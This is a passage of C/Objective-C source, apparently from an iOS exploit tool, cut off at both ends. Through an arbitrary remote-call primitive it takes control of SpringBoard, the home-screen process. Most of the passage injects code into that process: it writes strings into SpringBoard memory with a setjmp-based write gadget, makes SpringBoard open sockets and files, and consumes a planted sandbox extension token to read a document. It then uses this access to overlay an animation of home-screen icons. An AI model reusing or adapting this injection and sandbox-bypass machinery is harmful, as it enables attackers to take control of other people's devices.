    rc_session_call(&s, rectWGetFn, NULL, 0, 8000);
    int64_t botInset = (int64_t)rc_session_call(&s, lroundFn, NULL, 0, 8000);
    if (W < 200 || W > 2000 || H < 200 || H > 3000) { W = 390; H = 844; }
    if (topInset < 0 || topInset > 200) topInset = 47;
    if (botInset < 0 || botInset > 200) botInset = 34;
    double stageX = 14.0;
    double stageY = (double)(topInset > 44 ? topInset : 44) + 34.0;
    double stageW = (double)W - 28.0;
    double stageH = (double)H - stageY - ((double)(botInset > 24 ? botInset : 24) + 32.0);
    if (stageH < 240.0) stageH = 240.0;
    NSLog(@"[rc] dance: screen %lldx%lld insets %lld/%lld stage=(%g,%g,%g,%g)",
          (long long)W, (long long)H, (long long)topInset,
          (long long)botInset, stageX, stageY, stageW, stageH);

    // icon manager
    uint64_t ctrl = rc_msg(&s, ctrlCls, "sharedInstance", 0, 0, 0, 0, 0);
    uint64_t mgr = (ctrl && rc_responds(&s, ctrl, rc_sell("iconManager"))) ?
        rc_msg(&s, ctrl, "iconManager", 0, 0, 0, 0, 0) : 0;
    NSLog(@"[rc] dance: ctrl=%#llx mgr=%#llx", ctrl, mgr);
    if (!mgr) goto out_sess;

    // collect icon views via view hierarchy: rootFolderView.scrollView subviews
    // (pages) + dockListView; each container's SBIconView subviews
    static const int MAXD = 72;
    uint64_t views[MAXD];
    int N = 0;
    uint64_t rfc = rc_responds(&s, mgr, rc_sell("rootFolderController")) ?
        rc_msg_sel(&s, mgr, rc_sell("rootFolderController"), 0, 0, 0, 0, 0,
                   "rootFolderController") : 0;
    uint64_t rfv = (rfc && rc_responds(&s, rfc, rc_sell("rootFolderView"))) ?
        rc_msg_sel(&s, rfc, rc_sell("rootFolderView"), 0, 0, 0, 0, 0,
                   "rootFolderView") : 0;
    uint64_t scroll = 0;
    if (rfv) {
        if (rc_responds(&s, rfv, rc_sell("scrollView"))) {
            scroll = rc_msg_sel(&s, rfv, rc_sell("scrollView"), 0, 0, 0, 0,
                                0, "scrollView");
        }
        if (!scroll) {
            uint64_t kScroll = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                                      SB_STR(offKeyScroll), 0, 0, 0);
            if (kScroll)
                scroll = rc_msg(&s, rfv, "valueForKey:", 1, kScroll, 0, 0, 0);
        }
    }
    NSLog(@"[rc] dance: rfc=%#llx rfv=%#llx scroll=%#llx", rfc, rfv, scroll);
    uint64_t containers[16];
    int ncont = 0;
    if (scroll) {
        uint64_t subs = rc_msg(&s, scroll, "subviews", 0, 0, 0, 0, 0);
        if (subs) {
            uint64_t c = rc_msg(&s, subs, "count", 0, 0, 0, 0, 0);
            if (c > 12) c = 12;
            for (uint64_t i = 0; i < c && ncont < 15; i++) {
                uint64_t v = rc_msg(&s, subs, "objectAtIndex:", 1, i, 0, 0, 0);
                if (v) containers[ncont++] = v;
            }
        }
    }
    if (ncont == 0 && rfv && ncont < 15) containers[ncont++] = rfv;
    if (rc_responds(&s, mgr, rc_sell("dockListView"))) {
        uint64_t dl = rc_msg_sel(&s, mgr, rc_sell("dockListView"), 0, 0, 0,
                                 0, 0, "dockListView");
        if (dl && ncont < 16) containers[ncont++] = dl;
    }
    uint64_t selIsKind = rc_sell("isKindOfClass:");
    uint64_t selIcons = rc_sell("icons");
    uint64_t selVfI = rc_sell("iconViewForIcon:");
    uint64_t selDvfI = rc_sell("displayedIconViewForIcon:");
    uint64_t seenIcons[128];
    int nSeenIcon = 0;
    for (int ci = 0; ci < ncont && N < MAXD; ci++) {
        uint64_t cv = containers[ci];
        if (!rc_responds(&s, cv, selIsKind)) continue;
        uint64_t islv = rc_msg_sel(&s, cv, selIsKind, 1, clsILV, 0, 0, 0,
                                   "isKindOfClass:");
        if (!islv) continue;
        if (!rc_responds(&s, cv, selIcons)) continue;
        BOOL hasVf = rc_responds(&s, cv, selVfI);
        BOOL hasDvf = !hasVf && rc_responds(&s, cv, selDvfI);
        if (!hasVf && !hasDvf) continue;
        uint64_t icons = rc_msg_sel(&s, cv, selIcons, 0, 0, 0, 0, 0,
                                    "icons");
        if (!icons) continue;
        uint64_t cnt = rc_msg(&s, icons, "count", 0, 0, 0, 0, 0);
        if (cnt > 64) cnt = 64;
        for (uint64_t j = 0; j < cnt && N < MAXD; j++) {
            uint64_t icon = rc_msg(&s, icons, "objectAtIndex:", 1, j, 0, 0,
                                   0);
            if (!icon) continue;
            BOOL dupIcon = NO;
            for (int t = 0; t < nSeenIcon; t++)
                if (seenIcons[t] == icon) { dupIcon = YES; break; }
            if (dupIcon) continue;
            if (nSeenIcon < 128) seenIcons[nSeenIcon++] = icon;
            uint64_t v = hasVf ?
                rc_msg_sel(&s, cv, selVfI, 1, icon, 0, 0, 0,
                           "iconViewForIcon:") :
                rc_msg_sel(&s, cv, selDvfI, 1, icon, 0, 0, 0,
                           "displayedIconViewForIcon:");
            if (!v) continue;
            BOOL dup = NO;
            for (int t = 0; t < N; t++)
                if (views[t] == v) { dup = YES; break; }
            if (!dup) views[N++] = v;
        }
        if (!s.havePending) {
            NSLog(@"[rc] dance: session lost during icon collection");
            goto out_sess;
        }
        SLICE();
    }
    NSLog(@"[rc] dance: collected %d icon views", N);
    if (N < 1) goto out_sess;

    // baseIconSize: median of icon bounds width (extracted via FP chain)
    int widths[MAXD];
    int MN = N < 5 ? N : 5;
    uint64_t selBounds = rc_sell("bounds");
    for (int i = 0; i < MN; i++) {
        rc_msg(&s, views[i], "bounds", 0, 0, 0, 0, 0);
        rc_session_call(&s, rectWGetFn, NULL, 0, 8000);
        widths[i] = (int)(int64_t)rc_session_call(&s, lroundFn, NULL, 0, 8000);
        if (widths[i] < 10 || widths[i] > 200) widths[i] = 60;
    }
    for (int i = 0; i < MN; i++)
        for (int j = i + 1; j < MN; j++)
            if (widths[j] < widths[i]) { int t = widths[i]; widths[i] = widths[j]; widths[j] = t; }
    double baseSize = (double)widths[MN / 2];
    NSLog(@"[rc] dance: baseIconSize=%g (N=%d measured=%d)", baseSize, N, MN);
    SLICE();

    // ---- build animation archive in Terminus ----
    long ballIdx = (long)(arc4random_uniform((uint32_t)N));
    char docPathC[512];
    memset(docPathC, 0, sizeof(docPathC));
    char extTokenC[640];
    memset(extTokenC, 0, sizeof(extTokenC));
    archData = cxk_build_payload(N, ballIdx, stageX, stageY, stageW,
                                 stageH, baseSize, docPathC,
                                 sizeof(docPathC), extTokenC,
                                 sizeof(extTokenC));
    if (!archData.length || !docPathC[0]) goto out_sess;

    // dynamic strings into SB buffer (duration, window level, doc path)
    {
        char num[64];
        uint64_t data[10] = {0};
        snprintf(num, sizeof(num), "%.6f", T_Total);
        memcpy(data, num, strlen(num) + 1);
        rc_session_call_data(&s, setjmpFn,
            (uint64_t[]){buf + offDur}, 1, data, 10, 8000);
        memset(data, 0, sizeof(data));
        snprintf(num, sizeof(num), "1500.0");
        memcpy(data, num, strlen(num) + 1);
        rc_session_call_data(&s, setjmpFn,
            (uint64_t[]){buf + offWLevel}, 1, data, 10, 8000);
        // doc path (NUL terminated) chunked at 0x50 strides from offPath
        {
            const char *dp = docPathC;
            size_t dl = strlen(dp) + 1;
            int chunks = (int)((dl + RC_SPILL_BYTES - 1) / RC_SPILL_BYTES);
            for (int i = 0; i < chunks; i++) {
                uint64_t pd[10] = {0};
                size_t chunk = dl - (size_t)i * RC_SPILL_BYTES;
                if (chunk > RC_SPILL_BYTES) chunk = RC_SPILL_BYTES;
                memcpy(pd, dp + (size_t)i * RC_SPILL_BYTES, chunk);
                rc_session_call_data(&s, setjmpFn,
                    (uint64_t[]){buf + offPath +
                                 (uint64_t)i * RC_SPILL_STRIDE},
                    1, pd, 10, 8000);
            }
        }
        // sandbox extension token (NUL terminated), same chunked spill
        if (extTokenC[0]) {
            const char *tp = extTokenC;
            size_t tl = strlen(tp) + 1;
            int chunks = (int)((tl + RC_SPILL_BYTES - 1) / RC_SPILL_BYTES);
            for (int i = 0; i < chunks; i++) {
                uint64_t pd[10] = {0};
                size_t chunk = tl - (size_t)i * RC_SPILL_BYTES;
                if (chunk > RC_SPILL_BYTES) chunk = RC_SPILL_BYTES;
                memcpy(pd, tp + (size_t)i * RC_SPILL_BYTES, chunk);
                rc_session_call_data(&s, setjmpFn,
                    (uint64_t[]){buf + offToken +
                                 (uint64_t)i * RC_SPILL_STRIDE},
                    1, pd, 10, 8000);
            }
        }
    }
    // rect buffers: boundsRect at offRectA, stageRect at offRectB (64B one spill)
    {
        double br[4] = { 0.0, 0.0, (double)W, (double)H };
        double sr[4] = { stageX, stageY, stageW, stageH };
        uint8_t combo[64];
        memcpy(combo, br, 32);
        memcpy(combo + 32, sr, 32);
        uint64_t data[10] = {0};
        memcpy(data, combo, 64);
        rc_session_call_data(&s, setjmpFn,
            (uint64_t[]){buf + offRectA}, 1, data, 10, 8000);
    }
    SLICE();

    // ---- transport archive into SpringBoard ----
    uint64_t archiveObj = 0;
    uint64_t total = archData.length;
    // (A) SB connects out to Terminus server
    {
        int64_t fd = (int64_t)rc_session_call(&s, socketFn,
            (uint64_t[]){2, 1, 0}, 3, 8000);
        if (fd >= 0) {
            int cr = (int)rc_session_call(&s, connectFn,
                (uint64_t[]){fd, buf + offSock, 16}, 3, 8000);
            NSLog(@"[rc] dance: transportA connect ret=%d", cr);
            if (cr == 0) {
                uint64_t dbuf = rc_session_call(&s, mallocFn,
                    (uint64_t[]){total + 0x10}, 1, 8000);
                uint64_t got = 0;
                int guard = 0;
                while (dbuf && got < total && guard++ < 128) {
                    uint64_t want = total - got;
                    if (want > 0x10000) want = 0x10000;
                    int64_t r = (int64_t)rc_session_call(&s, readFn,
                        (uint64_t[]){fd, dbuf + got, want}, 3, 8000);
                    if (r <= 0) break;
                    got += (uint64_t)r;
                }
                NSLog(@"[rc] dance: transportA read got=%llu/%llu", got,
                      (unsigned long long)total);
                if (dbuf && got == total)
                    archiveObj = rc_msg(&s, dataCls, "dataWithBytes:length:", 2,
                                        dbuf, total, 0, 0);
            }
            rc_session_call(&s, closeFn, (uint64_t[]){fd}, 1, 8000);
        }
    }
    // (B) SB listens; Terminus sender thread connects and sends
    if (!archiveObj) {
        int64_t lfd = (int64_t)rc_session_call(&s, socketFn,
            (uint64_t[]){2, 1, 0}, 3, 8000);
        if (lfd >= 0) {
            int br = (int)rc_session_call(&s, bindFn,
                (uint64_t[]){lfd, buf + offSock2, 16}, 3, 8000);
            int lr = -1;
            if (br == 0)
                lr = (int)rc_session_call(&s, listenFn,
                    (uint64_t[]){lfd, 1}, 2, 8000);
            NSLog(@"[rc] dance: transportB listen fd=%lld bind=%d listen=%d",
                  (long long)lfd, br, lr);
            if (br == 0 && lr == 0) {
                cxk_start_sender();
                int64_t cfd = (int64_t)rc_session_call(&s, acceptFn,
                    (uint64_t[]){lfd, 0, 0}, 3, 12000);
                NSLog(@"[rc] dance: transportB accept fd=%lld", (long long)cfd);
                if (cfd >= 0) {
                    uint64_t dbuf = rc_session_call(&s, mallocFn,
                        (uint64_t[]){total + 0x10}, 1, 8000);
                    uint64_t got = 0;
                    int guard = 0;
                    while (dbuf && got < total && guard++ < 128) {
                        uint64_t want = total - got;
                        if (want > 0x10000) want = 0x10000;
                        int64_t r = (int64_t)rc_session_call(&s, readFn,
                            (uint64_t[]){cfd, dbuf + got, want}, 3, 8000);
                        if (r <= 0) break;
                        got += (uint64_t)r;
                    }
                    NSLog(@"[rc] dance: transportB read got=%llu/%llu", got,
                          (unsigned long long)total);
                    if (dbuf && got == total)
                        archiveObj = rc_msg(&s, dataCls,
                                            "dataWithBytes:length:", 2, dbuf,
                                            total, 0, 0);
                    rc_session_call(&s, closeFn, (uint64_t[]){cfd}, 1, 8000);
                }
            }
            rc_session_call(&s, closeFn, (uint64_t[]){lfd}, 1, 8000);
        }
    }
    // (C) pasteboard
    if (!archiveObj) {
        uint64_t pbCls = rc_nsclass("UIPasteboard");
        uint64_t tstr = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                               SB_STR(offPasteType), 0, 0, 0);
        uint64_t pb = pbCls ? rc_msg_sel(&s, pbCls,
            rc_sell("generalPasteboard"), 0, 0, 0, 0, 0,
            "generalPasteboard") : 0;
        archiveObj = (pb && tstr) ? rc_msg(&s, pb, "dataForPasteboardType:",
                                           1, tstr, 0, 0, 0) : 0;
        NSLog(@"[rc] dance: transportC pasteboard data=%#llx", archiveObj);
    }
    // (E) sandbox extension consume then open/read Documents copy
    if (!archiveObj && sbConsumeFn && extTokenC[0]) {
        uint64_t lt = strlenFn ? rc_session_call(&s, strlenFn,
            (uint64_t[]){SB_STR(offToken)}, 1, 8000) : 0;
        uint64_t lp = strlenFn ? rc_session_call(&s, strlenFn,
            (uint64_t[]){SB_STR(offPath)}, 1, 8000) : 0;
        NSLog(@"[rc] dance: planted strlen tok=%llu (local %zu) "
              "path=%llu (local %zu)", lt, strlen(extTokenC), lp,
              strlen(docPathC));
        int64_t h = (int64_t)rc_session_call(&s, sbConsumeFn,
            (uint64_t[]){SB_STR(offToken)}, 1, 8000);
        NSLog(@"[rc] dance: transportE consume cstr=%#llx handle=%lld",
              (uint64_t)SB_STR(offToken), (long long)h);
        if (h >= 0) {
            int64_t ffd = (int64_t)rc_session_call(&s, openFn,
                (uint64_t[]){SB_STR(offPath), 0, 0}, 2, 8000);
            NSLog(@"[rc] dance: transportE open fd=%lld", (long long)ffd);
            if (ffd >= 0) {
                uint64_t dbuf = rc_session_call(&s, mallocFn,
                    (uint64_t[]){total + 0x10}, 1, 8000);
                uint64_t got = 0;
                int guard = 0;
                while (dbuf && got < total && guard++ < 128) {
                    uint64_t want = total - got;
                    if (want > 0x10000) want = 0x10000;
                    int64_t r = (int64_t)rc_session_call(&s, readFn,
                        (uint64_t[]){ffd, dbuf + got, want}, 3, 8000);
                    if (r <= 0) break;
                    got += (uint64_t)r;
                }
                NSLog(@"[rc] dance: transportE read got=%llu/%llu", got,
                      (unsigned long long)total);
                if (dbuf && got == total)
                    archiveObj = rc_msg(&s, dataCls, "dataWithBytes:length:",
                                        2, dbuf, total, 0, 0);
                rc_session_call(&s, closeFn, (uint64_t[]){ffd}, 1, 8000);
            }
        }
    }
    // (D) POSIX open/read of the Documents copy
    if (!archiveObj) {
        int64_t ffd = (int64_t)rc_session_call(&s, openFn,
            (uint64_t[]){SB_STR(offPath), 0, 0}, 2, 8000);
        NSLog(@"[rc] dance: transportD open fd=%lld", (long long)ffd);
        if (ffd >= 0) {
            uint64_t dbuf = rc_session_call(&s, mallocFn,
                (uint64_t[]){total + 0x10}, 1, 8000);
            uint64_t got = 0;
            int guard = 0;
            while (dbuf && got < total && guard++ < 128) {
                uint64_t want = total - got;
                if (want > 0x10000) want = 0x10000;
                int64_t r = (int64_t)rc_session_call(&s, readFn,
                    (uint64_t[]){ffd, dbuf + got, want}, 3, 8000);
                if (r <= 0) break;
                got += (uint64_t)r;
            }
            NSLog(@"[rc] dance: transportD read got=%llu/%llu", got,
                  (unsigned long long)total);
            if (dbuf && got == total)
                archiveObj = rc_msg(&s, dataCls, "dataWithBytes:length:", 2,
                                    dbuf, total, 0, 0);
            rc_session_call(&s, closeFn, (uint64_t[]){ffd}, 1, 8000);
        }
    }
    if (!archiveObj) {
        NSLog(@"[rc] dance: all transports failed");
        goto out_sess;
    }
    {
        uint64_t dl = rc_msg(&s, archiveObj, "length", 0, 0, 0, 0, 0);
        NSLog(@"[rc] dance: archive obj=%#llx len=%llu", archiveObj, dl);
        if (dl != archData.length) goto out_sess;
    }
    uint64_t rootArr = rc_msg(&s, unarchCls, "unarchiveObjectWithData:", 1,
                              archiveObj, 0, 0, 0);
    NSLog(@"[rc] dance: unarchive -> %#llx", rootArr);
    if (!rootArr) goto out_sess;

    // fetch top-level arrays
    uint64_t aPosX = rc_msg(&s, rootArr, "objectAtIndex:", 1, 0, 0, 0, 0);
    uint64_t aPosY = rc_msg(&s, rootArr, "objectAtIndex:", 1, 1, 0, 0, 0);
    uint64_t aRot = rc_msg(&s, rootArr, "objectAtIndex:", 1, 2, 0, 0, 0);
    uint64_t aSc = rc_msg(&s, rootArr, "objectAtIndex:", 1, 3, 0, 0, 0);
    uint64_t aOp = rc_msg(&s, rootArr, "objectAtIndex:", 1, 4, 0, 0, 0);
    uint64_t aZs = rc_msg(&s, rootArr, "objectAtIndex:", 1, 5, 0, 0, 0);
    uint64_t aBlurVals = rc_msg(&s, rootArr, "objectAtIndex:", 1, 6, 0, 0, 0);
    uint64_t aBlurTimes = rc_msg(&s, rootArr, "objectAtIndex:", 1, 7, 0, 0, 0);
    uint64_t aContVals = rc_msg(&s, rootArr, "objectAtIndex:", 1, 8, 0, 0, 0);
    uint64_t aContTimes = rc_msg(&s, rootArr, "objectAtIndex:", 1, 9, 0, 0, 0);
    uint64_t aRootVals = rc_msg(&s, rootArr, "objectAtIndex:", 1, 10, 0, 0, 0);
    uint64_t aRootTimes = rc_msg(&s, rootArr, "objectAtIndex:", 1, 11, 0, 0, 0);
    uint64_t aFlags = rc_msg(&s, rootArr, "objectAtIndex:", 1, 12, 0, 0, 0);
    if (!aPosX || !aPosY || !aRot || !aSc || !aOp || !aZs || !aBlurVals ||
        !aBlurTimes || !aContVals || !aContTimes || !aRootVals ||
        !aRootTimes || !aFlags) {
        NSLog(@"[rc] dance: archive fetch failed");
        goto out_sess;
    }
    // NSString keys
    uint64_t kZPos = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                            SB_STR(offZPos), 0, 0, 0);
    uint64_t kOp = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                          SB_STR(offOpKey), 0, 0, 0);
    uint64_t kX = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                         SB_STR(offKeyX), 0, 0, 0);
    uint64_t kY = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                         SB_STR(offKeyY), 0, 0, 0);
    uint64_t kRot = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                           SB_STR(offKeyRot), 0, 0, 0);
    uint64_t kSc = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                          SB_STR(offKeySc), 0, 0, 0);
    uint64_t kAnim = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                            SB_STR(offAnimKey), 0, 0, 0);
    uint64_t kOpAnim = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                              SB_STR(offOpAnimKey), 0, 0, 0);
    if (!kZPos || !kOp || !kX || !kY || !kRot || !kSc || !kAnim || !kOpAnim)
        goto out_sess;

    // templates
    uint64_t tmplX = 0, tmplY = 0, tmplRot = 0, tmplSc = 0, tmplOp = 0;
#define CXK_MK_TMPL(var, keyobj) do { \
        var = rc_msg(&s, animCls, "animationWithKeyPath:", 1, (keyobj), 0, 0, 0); \
        rc_session_call(&s, atofFn, (uint64_t[]){SB_STR(offDur)}, 1, 8000); \
        if (var) rc_msg(&s, var, "setDuration:", 0, 0, 0, 0, 0); \
    } while (0)
    CXK_MK_TMPL(tmplX, kX);
    CXK_MK_TMPL(tmplY, kY);
    CXK_MK_TMPL(tmplRot, kRot);
    CXK_MK_TMPL(tmplSc, kSc);
    CXK_MK_TMPL(tmplOp, kOp);
#undef CXK_MK_TMPL
    NSLog(@"[rc] dance: tmpls X=%#llx Y=%#llx rot=%#llx sc=%#llx op=%#llx",
          tmplX, tmplY, tmplRot, tmplSc, tmplOp);
    if (!tmplX || !tmplY || !tmplRot || !tmplSc || !tmplOp) goto out_sess;

    // transaction
    rc_msg(&s, txCls, "begin", 0, 0, 0, 0, 0);
    rc_msg(&s, txCls, "setDisableActions:", 1, 1, 0, 0, 0);

    // create window (use the key window's scene when available)
    uint64_t keyWin0 = rc_msg(&s, app, "keyWindow", 0, 0, 0, 0, 0);
    uint64_t sceneSrc = keyWin0 ? keyWin0 : hostWin;
    uint64_t scene = rc_msg(&s, sceneSrc, "windowScene", 0, 0, 0, 0, 0);
    if (!scene && keyWin0)
        scene = rc_msg(&s, hostWin, "windowScene", 0, 0, 0, 0, 0);
    NSLog(@"[rc] dance: keyWin=%#llx scene=%#llx", keyWin0, scene);
    uint64_t win = rc_msg(&s, winCls, "alloc", 0, 0, 0, 0, 0);
    if (scene) {
        win = rc_msg_sel(&s, win, rc_sell("initWithWindowScene:"), 1, scene,
                         0, 0, 0, "initWithWindowScene:");
    } else {
        win = rc_msg_sel(&s, win, rc_sell("initWithFrame:"), 0, 0, 0, 0, 0,
                         "initWithFrame:");
    }
    NSLog(@"[rc] dance: win=%#llx", win);
    if (!win) goto out_tx;
    rc_msg(&s, win, "setBackgroundColor:", 1, 0, 0, 0, 0);
    rc_msg(&s, win, "setUserInteractionEnabled:", 1, 0, 0, 0, 0);
    // window level
    rc_session_call(&s, atofFn, (uint64_t[]){SB_STR(offWLevel)}, 1, 8000);
    rc_msg(&s, win, "setWindowLevel:", 0, 0, 0, 0, 0);
    // set frame = boundsRect via NSValue trick
    {
        uint64_t v = rc_session_call(&s, g_rcMsgSend, (uint64_t[]){
            valCls, rc_sell("valueWithBytes:objCType:"),
            buf + offRectA, SB_STR(offRectType)}, 4, 8000);
        if (v) {
            rc_session_call(&s, g_rcMsgSend, (uint64_t[]){
                v, rc_sell("CGRectValue")}, 2, 8000);
            rc_session_call(&s, g_rcMsgSend, (uint64_t[]){
                win, rc_sell("setFrame:")}, 2, 8000);
        }
    }
    rc_msg(&s, win, "setHidden:", 1, 1, 0, 0, 0);   // stay hidden while building

    // stage view (its layer clock is set to T0 so every animation starts
    // simultaneously at T0)
    uint64_t stage = rc_msg(&s, viewCls, "alloc", 0, 0, 0, 0, 0);
    {
        uint64_t v = rc_session_call(&s, g_rcMsgSend, (uint64_t[]){
            valCls, rc_sell("valueWithBytes:objCType:"),
            buf + offRectA, SB_STR(offRectType)}, 4, 8000);
        if (v) {
            rc_session_call(&s, g_rcMsgSend, (uint64_t[]){
                v, rc_sell("CGRectValue")}, 2, 8000);
            stage = rc_session_call(&s, g_rcMsgSend, (uint64_t[]){
                stage, rc_sell("initWithFrame:")}, 2, 8000);
        } else {
            stage = rc_msg(&s, stage, "init", 0, 0, 0, 0, 0);
        }
    }
    if (!stage) goto out_tx;
    rc_msg(&s, stage, "setBackgroundColor:", 1, 0, 0, 0, 0);
    rc_msg(&s, win, "addSubview:", 1, stage, 0, 0, 0);
    // freeze stage clock at local time 0 while we install every animation
    {
        uint64_t sl = rc_msg(&s, stage, "layer", 0, 0, 0, 0, 0);
        if (sl) {
            rc_session_call(&s, strtofFn,
                (uint64_t[]){SB_STR(offZero), 0}, 2, 8000);
            rc_msg_sel(&s, sl, rc_sell("setSpeed:"), 0, 0, 0, 0, 0,
                       "setSpeed:");
        }
    }

    // blur view
    uint64_t eff = rc_msg_sel(&s, blurCls, rc_sell("effectWithStyle:"), 1, 16,
                              0, 0, 0, "effectWithStyle:");
    uint64_t viz = eff ? rc_msg(&s, vizCls, "alloc", 0, 0, 0, 0, 0) : 0;
    if (viz) {
        uint64_t v = rc_session_call(&s, g_rcMsgSend, (uint64_t[]){
            valCls, rc_sell("valueWithBytes:objCType:"),
            buf + offRectA, SB_STR(offRectType)}, 4, 8000);
        if (v) {
            rc_session_call(&s, g_rcMsgSend, (uint64_t[]){
                v, rc_sell("CGRectValue")}, 2, 8000);
            viz = rc_session_call(&s, g_rcMsgSend, (uint64_t[]){
                viz, rc_sell("initWithFrame:")}, 2, 8000);
        } else {
            viz = 0;
        }
    }
    if (viz) {
        rc_msg(&s, viz, "setEffect:", 1, eff, 0, 0, 0);
        rc_msg(&s, viz, "setUserInteractionEnabled:", 1, 0, 0, 0, 0);
        rc_msg(&s, stage, "addSubview:", 1, viz, 0, 0, 0);
        uint64_t bl = rc_msg(&s, viz, "layer", 0, 0, 0, 0, 0);
        if (bl) {
            rc_session_call(&s, strtofFn,
                (uint64_t[]){SB_STR(offZero), 0}, 2, 8000);
            rc_msg_sel(&s, bl, rc_sell("setOpacity:"), 0, 0, 0, 0, 0,
                       "setOpacity:");
            uint64_t a = rc_msg(&s, animCls, "animationWithKeyPath:", 1, kOp,
                                0, 0, 0);
            rc_session_call(&s, atofFn,
                (uint64_t[]){SB_STR(offDur)}, 1, 8000);
            if (a) {
                rc_msg(&s, a, "setDuration:", 0, 0, 0, 0, 0);
                rc_msg(&s, a, "setValues:", 1, aBlurVals, 0, 0, 0);
                rc_msg(&s, a, "setKeyTimes:", 1, aBlurTimes, 0, 0, 0);
                rc_msg_sel(&s, bl, rc_sell("addAnimation:forKey:"), 2, a,
                           kAnim, 0, 0, "addAnimation:forKey:");
            }
        }
    }
    // sprites container view (model opacity 0; animation shows it)
    uint64_t cont = rc_msg(&s, viewCls, "alloc", 0, 0, 0, 0, 0);
    {
        uint64_t v = rc_session_call(&s, g_rcMsgSend, (uint64_t[]){
            valCls, rc_sell("valueWithBytes:objCType:"),
            buf + offRectA, SB_STR(offRectType)}, 4, 8000);
        if (v) {
            rc_session_call(&s, g_rcMsgSend, (uint64_t[]){
                v, rc_sell("CGRectValue")}, 2, 8000);
            cont = rc_session_call(&s, g_rcMsgSend, (uint64_t[]){
                cont, rc_sell("initWithFrame:")}, 2, 8000);
        } else {
            cont = rc_msg(&s, cont, "init", 0, 0, 0, 0, 0);
        }
    }
    if (!cont) goto out_tx;
    rc_msg(&s, cont, "setUserInteractionEnabled:", 1, 0, 0, 0, 0);
    rc_msg(&s, stage, "addSubview:", 1, cont, 0, 0, 0);
    {
        uint64_t cl = rc_msg(&s, cont, "layer", 0, 0, 0, 0, 0);
        if (cl) {
            rc_session_call(&s, strtofFn,
                (uint64_t[]){SB_STR(offZero), 0}, 2, 8000);
            rc_msg_sel(&s, cl, rc_sell("setOpacity:"), 0, 0, 0, 0, 0,
                       "setOpacity:");
            uint64_t a = rc_msg(&s, animCls, "animationWithKeyPath:", 1, kOp,
                                0, 0, 0);
            rc_session_call(&s, atofFn,
                (uint64_t[]){SB_STR(offDur)}, 1, 8000);
            if (a) {
                rc_msg(&s, a, "setDuration:", 0, 0, 0, 0, 0);
                rc_msg(&s, a, "setValues:", 1, aContVals, 0, 0, 0);
                rc_msg(&s, a, "setKeyTimes:", 1, aContTimes, 0, 0, 0);
                rc_msg_sel(&s, cl, rc_sell("addAnimation:forKey:"), 2, a,
                           kAnim, 0, 0, "addAnimation:forKey:");
            }
        }
    }
    SLICE();

    // snapshots: one sprite per icon
    int added = 0;
    for (int i = 0; i < N; i++) {
        uint64_t snap = rc_msg_sel(&s, views[i],
            rc_sell("snapshotViewAfterScreenUpdates:"), 1, 0, 0, 0, 0,
            "snapshotViewAfterScreenUpdates:");
        if (!snap) {
            uint64_t iv = rc_msg_sel(&s, views[i], rc_sell("_iconImageView"),
                                     0, 0, 0, 0, 0, "_iconImageView");
            if (iv)
                snap = rc_msg_sel(&s, iv,
                    rc_sell("snapshotViewAfterScreenUpdates:"), 1, 0, 0, 0,
                    0, "snapshotViewAfterScreenUpdates:");
        }
        if (!snap) {
            NSLog(@"[rc] dance: icon %d snapshot nil", i);
            continue;
        }
        rc_msg(&s, cont, "addSubview:", 1, snap, 0, 0, 0);
        uint64_t layer = rc_msg(&s, snap, "layer", 0, 0, 0, 0, 0);
        if (!layer) continue;
        uint64_t zv = rc_msg(&s, aZs, "objectAtIndex:", 1, (uint64_t)i, 0, 0, 0);
        if (zv) rc_msg(&s, layer, "setValue:forKey:", 2, zv, kZPos, 0, 0);
        uint64_t fv = rc_msg(&s, aFlags, "objectAtIndex:", 1, (uint64_t)i,
                             0, 0, 0);
        uint64_t rotNeed = fv ? rc_msg(&s, fv, "intValue", 0, 0, 0, 0, 0) : 1;
        uint64_t arrs[4] = { aPosX, aPosY, aRot, aSc };
        uint64_t tmpls[4] = { tmplX, tmplY, tmplRot, tmplSc };
        for (int ai = 0; ai < 4; ai++) {
            if (ai == 2 && !rotNeed) continue;
            uint64_t da = rc_msg(&s, arrs[ai], "objectAtIndex:", 1,
                                 (uint64_t)i, 0, 0, 0);
            if (!da) continue;
            rc_msg(&s, tmpls[ai], "setValues:", 1, da, 0, 0, 0);
            rc_msg_sel(&s, layer, rc_sell("addAnimation:forKey:"), 2,
                       tmpls[ai], 0, 0, 0, "addAnimation:forKey:");
        }
        if (i == ballIdx) {
            uint64_t oa = rc_msg(&s, aOp, "objectAtIndex:", 1, (uint64_t)i,
                                 0, 0, 0);
            if (oa) {
                uint64_t oaN = rc_msg(&s, oa, "count", 0, 0, 0, 0, 0);
                if (oaN) {
                    rc_msg(&s, tmplOp, "setValues:", 1, oa, 0, 0, 0);
                    rc_msg_sel(&s, layer, rc_sell("addAnimation:forKey:"),
                               2, tmplOp, kOpAnim, 0, 0,
                               "addAnimation:forKey:");
                }
            }
        }
        added++;
        if ((i & 1) == 0) SLICE();
    }
    NSLog(@"[rc] dance: sprites added=%d/%d", added, N);

    // root folder view hide animation (beginTime set to T0 at the end)
    NSLog(@"[rc] dance: rootFolderView(for anim)=%#llx", rfv);
    uint64_t rootLayer = rfv ? rc_msg(&s, rfv, "layer", 0, 0, 0, 0, 0) : 0;
    uint64_t rootAnim = 0;
    if (rootLayer) {
        rootAnim = rc_msg(&s, animCls, "animationWithKeyPath:", 1, kOp, 0, 0, 0);
        rc_session_call(&s, atofFn, (uint64_t[]){SB_STR(offDur)}, 1, 8000);
        if (rootAnim) {
            rc_msg(&s, rootAnim, "setDuration:", 0, 0, 0, 0, 0);
            rc_msg(&s, rootAnim, "setValues:", 1, aRootVals, 0, 0, 0);
            rc_msg(&s, rootAnim, "setKeyTimes:", 1, aRootTimes, 0, 0, 0);
        }
    }

    // arm end-of-show cleanup BEFORE T0: hide our window, drop stage,
    // restore SpringBoard's key window (fixed 48 s delay, planted offDelay)
    {
        uint64_t numCls2 = rc_nsclass("NSNumber");
        uint64_t yesObj = numCls2 ? rc_msg(&s, numCls2, "numberWithBool:", 1,
